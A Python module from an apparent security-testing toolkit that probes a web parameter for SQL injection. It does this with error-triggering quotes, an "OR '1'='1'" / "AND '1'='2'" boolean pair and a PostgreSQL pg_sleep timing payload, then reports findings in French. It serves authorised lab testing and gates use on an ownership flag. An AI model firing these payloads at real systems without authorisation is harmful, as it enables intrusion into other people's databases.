"""SQL injection probe: send standard payloads and classify the responses.

Classes: ``error`` (database error message in the response), ``boolean``
(true/false payloads change the response), ``time`` (``pg_sleep`` delays the
response). Payloads only read data; they target the lab's PostgreSQL.
"""

from __future__ import annotations

import time
from dataclasses import dataclass
from typing import Literal

import requests

from redteam.http import GuardedSession, csrf_token
from redteam.report import Finding, Report

ERROR_SIGNATURES = (
    "syntax error",
    "unterminated quoted string",
    "sqlstate",
    "psycopg",
    "pg_query",
    "sqlite3.operationalerror",
    "you have an error in your sql syntax",
    "ora-0",
    "odbc",
)
ERROR_PAYLOADS = ("'", '"', "')", "' --")
BOOLEAN_PAIRS = (("zzz' OR '1'='1' --", "zzz' AND '1'='2' --"),)
TIME_PAYLOAD = "zzz' OR 1=(SELECT 1 FROM pg_sleep({delay})) --"


@dataclass
class ProbeConfig:
    url: str
    param: str
    method: Literal["get", "post"] = "get"
    base_value: str = "test"
    extra: dict[str, str] | None = None
    sleep_seconds: float = 2.0


def _send(session: GuardedSession, config: ProbeConfig, value: str) -> tuple[requests.Response, float]:
    data = {**(config.extra or {}), config.param: value}
    start = time.monotonic()
    if config.method == "post":
        token = csrf_token(session.get(config.url).text, config.url)
        if token:
            data[token[0]] = token[1]
        response = session.post(config.url, data=data)
    else:
        response = session.get(config.url, params=data)
    return response, time.monotonic() - start


def _signature(text: str) -> str | None:
    lowered = text.lower()
    return next((s for s in ERROR_SIGNATURES if s in lowered), None)


def probe(config: ProbeConfig, i_own_this_target: bool = False) -> Report:
    session = GuardedSession(i_own_this_target, timeout=config.sleep_seconds + 10)
    report = Report("sqli-probe", f"{config.url} [{config.method.upper()} {config.param}]")
    baseline, baseline_time = _send(session, config, config.base_value)
    report.notes.append(
        f"référence : HTTP {baseline.status_code}, {len(baseline.text)} octets, {baseline_time:.2f} s"
    )

    for payload in ERROR_PAYLOADS:
        response, _ = _send(session, config, config.base_value + payload)
        signature = _signature(response.text)
        if signature and not _signature(baseline.text):
            report.add(
                Finding(
                    "sqli-error",
                    "high",
                    "Erreur SQL renvoyée au client",
                    config.url,
                    f"payload {payload!r} -> « {signature} » (HTTP {response.status_code})",
                )
            )
            break

    for true_payload, false_payload in BOOLEAN_PAIRS:
        true_resp, _ = _send(session, config, true_payload)
        false_resp, _ = _send(session, config, false_payload)
        differs = (
            true_resp.status_code != false_resp.status_code
            or abs(len(true_resp.text) - len(false_resp.text)) > 20
        )
        if differs and not _signature(true_resp.text):
            report.add(
                Finding(
                    "sqli-boolean",
                    "high",
                    "Comportement modifié par une condition SQL",
                    config.url,
                    f"vrai: HTTP {true_resp.status_code}/{len(true_resp.text)} o, "
                    f"faux: HTTP {false_resp.status_code}/{len(false_resp.text)} o",
                )
            )

    response, elapsed = _send(session, config, TIME_PAYLOAD.format(delay=config.sleep_seconds))
    if elapsed >= baseline_time + config.sleep_seconds * 0.8:
        report.add(
            Finding(
                "sqli-time",
                "critical",
                "Injection temporelle (pg_sleep exécuté)",
                config.url,
                f"{elapsed:.2f} s contre {baseline_time:.2f} s de référence",
            )
        )
    if not report.findings:
        report.notes.append("aucun indice d'injection : requête probablement paramétrée")
    return report
